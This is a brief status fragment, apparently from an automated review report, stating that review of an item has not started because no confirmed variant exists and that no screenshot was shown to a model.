Not-reviewed after 0 of 2 correction rounds and 0 reviews. The review judges how the evidence is presented, not the verdict. No screenshot was shown to a model.

```text
Review not started: no confirmed variant to present.
```

</details>
